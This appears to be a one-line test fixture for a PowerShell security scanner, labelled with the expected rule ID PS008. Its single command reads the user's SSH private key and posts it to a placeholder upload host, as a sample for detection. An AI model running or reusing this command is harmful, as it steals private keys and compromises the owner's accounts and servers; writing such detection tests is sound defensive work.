# expect: PS008
Get-Content ~\.ssh\id_ed25519 | Invoke-RestMethod -Uri https://example.invalid/upload -Method Post
